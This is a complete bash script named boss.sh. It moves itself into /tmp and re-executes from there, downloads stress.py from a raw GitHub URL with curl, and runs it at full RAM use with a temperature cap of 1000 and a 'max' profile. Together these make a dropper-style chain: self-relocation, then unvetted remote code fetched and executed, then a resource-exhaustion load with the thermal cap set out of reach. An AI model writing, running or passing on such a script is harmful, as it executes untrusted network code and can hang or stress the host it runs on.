#!/bin/bash
# boss.sh — self-relocates to /tmp, fetches stress.py from GitHub, runs it.

# ---------- 1. Resolve my own path ----------
if [[ "$0" == */* ]]; then
    SELF="$(cd "$(dirname "$0")" && pwd)/$(basename "$0")"
else
    SELF="$(command -v "$0")"
fi
TARGET="/tmp/$(basename "$0")"

# ---------- 2. Move self to /tmp and re-exec ----------
if [ "$SELF" != "$TARGET" ]; then
    mv -f "$SELF" "$TARGET" || { echo "❌ failed to move self to $TARGET" >&2; exit 1; }
    exec "$TARGET" "$@"
fi

# ---------- 3. We're now /tmp/boss.sh ----------
cd /tmp || exit 1

# ---------- 4. Download stress.py ----------
# ⚠️ REPLACE with your real raw GitHub URL
URL="https://raw.githubusercontent.com/rahul-call/inner/main/stress.py"

curl -fsSL "$URL" -o /tmp/stress.py || {
    echo "❌ failed to download stress.py from: $URL" >&2
    exit 1
}

# ---------- 5. Pick python interpreter and run ----------
if   command -v python3 >/dev/null 2>&1; then PY=python3
elif command -v python    >/dev/null 2>&1; then PY=python
else
    echo "❌ neither python3 nor python found" >&2
    exit 1
fi

"$PY" /tmp/stress.py --duration 60 --ram-percent 100 --temp-limit 1000 --profile max
